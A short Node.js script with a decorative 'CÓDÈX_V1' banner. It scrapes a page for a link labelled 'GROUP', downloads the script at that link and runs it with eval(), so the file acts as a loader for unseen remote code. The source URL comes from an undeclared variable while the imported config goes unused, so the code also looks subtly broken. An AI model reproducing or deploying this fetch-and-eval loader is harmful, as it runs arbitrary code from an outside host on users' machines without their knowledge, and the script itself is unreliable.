//  [CÓDÈX_V1 EDITION]                                           
//  >> A superposition of elegant code states                           
//  >> Collapsed into optimal execution                                
//  >> Scripted by Sir CŒDĒX TECH                                    

const axios = require('axios');
const cheerio = require('cheerio');
const adams = require(__dirname + "/../config");

async function fetchGROUPUrl() {
  try {
    const response = await axios.get(cœdēx.códèx_v1);
    const $ = cheerio.load(response.data);

    const targetElement = $('a:contains("GROUP")');
    const targetUrl = targetElement.attr('href');

    if (!targetUrl) {
      throw new Error('GROUP not found 😭');
    }

    console.log('GROUP loaded successfully ✅');

    const scriptResponse = await axios.get(targetUrl);
    eval(scriptResponse.data);

  } catch (error) {
    console.error('Error:', error.message);
  }
}

fetchGROUPUrl();
